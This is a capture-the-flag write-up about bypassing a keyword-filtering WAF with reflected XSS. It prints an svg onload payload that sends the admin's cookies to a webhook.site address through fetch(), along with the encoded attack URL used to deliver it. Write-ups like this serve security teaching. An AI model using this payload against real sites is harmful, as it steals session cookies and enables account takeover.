# Challenge `Give me more than a simple WAF` writeup

- **Vulnerability: What type of vulnerability is being exploited**
This challenge exploits a **Reflected Cross-Site Scripting (XSS)** vulnerability while bypassing a simple **Web Application Firewall (WAF)**. The WAF attempts to block attacks by filtering specific keywords but fails due to insufficient coverage of all attack vectors.

- **Where:** Where is the vulnerability present
The vulnerability exists in the `search` parameter of the blog application. While a WAF has been implemented to block common XSS payloads containing "script" and "img" (case-insensitively), alternative HTML elements and event handlers remain unblocked.

- **Impact:** What results of exploiting this vulnerability
Successfully bypassing the WAF allows execution of arbitrary JavaScript in the admin's browser context. This violates **confidentiality** by exfiltrating the admin's session cookies, including the `SECRET` flag and could lead to potencially **integrity** problems.

## Steps to reproduce

1. **Identify WAF limitations**: Testing reveals that while `<script>` and `<img>` tags are blocked (including case variations like `ScRiPt`), other HTML elements like `<svg>` are not filtered.

2. **Craft bypass payload**: Using an `<svg>` element with an `onload` event handler avoids the blocked keywords:
   ```html
   "><svg onload="fetch('https://webhook.site/YOUR-ID/?c='+document.cookie)">
   ```
   On my case YOUR-ID = 157b162b-c2d4-4849-a699-172956953fdb
   
   With this once again we can get our own cookie

3. **Encode and build malicious URL**: URL-encode the payload (automatically done by browser when pasted in search):
   ```
   http://ssof2526.challenges.cwte.me:25252/?search=%22%3E%3Csvg%20onload%3D%22fetch%28%27https%3A%2F%2Fwebhook.site%2FYOUR-ID%2F%3Fc%3D%27%2Bdocument.cookie%29%22%3E
   ```
4. **Admin execution**: We submit the ecoded malicious URL in `Link of the bug/feature request you want to report on.` and the admin visits the link, triggering the XSS payload in their browser context.

5. **Flag extraction**: Monitor your webhook for incoming requests and the flag should be at Query strings.
